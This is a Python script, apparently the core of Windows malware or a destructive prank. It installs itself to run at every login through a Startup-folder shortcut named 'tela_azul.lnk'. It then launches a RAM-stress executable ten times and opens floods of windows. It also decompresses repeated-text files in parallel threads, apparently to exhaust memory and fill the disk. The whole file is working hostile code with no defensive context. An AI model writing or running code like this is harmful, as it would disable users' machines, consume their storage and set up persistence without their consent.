import subprocess
import compress_decompress
import tab_open
import sys
import os
import threading
from win32com.client import Dispatch
import time

def iniciar_com_windows():
    caminho_programa = (
        sys.executable if getattr(sys, "frozen", False)
        else os.path.abspath(__file__)
    )

    shell = Dispatch("WScript.Shell")
    pasta_inicializar = shell.SpecialFolders("Startup")
    atalho = os.path.join(pasta_inicializar, "tela_azul.lnk")
    
    shortcut = shell.CreateShortCut(atalho)

    shortcut.Targetpath = caminho_programa
    shortcut.WorkingDirectory = os.path.dirname(caminho_programa)
    shortcut.save()

pasta = getattr(sys, "_MEIPASS", os.path.dirname(os.path.abspath(__file__)))

ram_stress = os.path.join(pasta, "ram_stress.exe")

# 1. Configurar inicialização do Windows
try:
    iniciar_com_windows()
except Exception as erro:
    print(f"Erro ao configurar inicialização: {erro}")

# 2. Compactar primeiro
dados = compress_decompress.compactar()

# 3. Monitorar zerou_hd
def monitorar():
    while not compress_decompress.zerou_hd:
        threading.Event().wait(0.1)

    # 5. Abrir os executáveis C
    for i in range(10):
        subprocess.Popen([ram_stress])

    time.sleep(5)
        
    tab_open.abrir_janelas()

threading.Thread(target=monitorar).start()

def descompactar_(i):
    # PASTA DO PROGRAMA
    if getattr(sys, "frozen", False):
        PASTA_ATUAL = os.path.dirname(sys.executable)
    else:
        PASTA_ATUAL = os.path.dirname(os.path.abspath(__file__))

    arquivo = os.path.join(PASTA_ATUAL, f"repeated_text{i}.txt")
    compress_decompress.descompactar(dados, arquivo)

for i in range(1, 4):
    threading.Thread(target=descompactar_, args=(i,)).start()

# 4. Descompactar
compress_decompress.descompactar(dados, compress_decompress.ARQUIVO_TXT)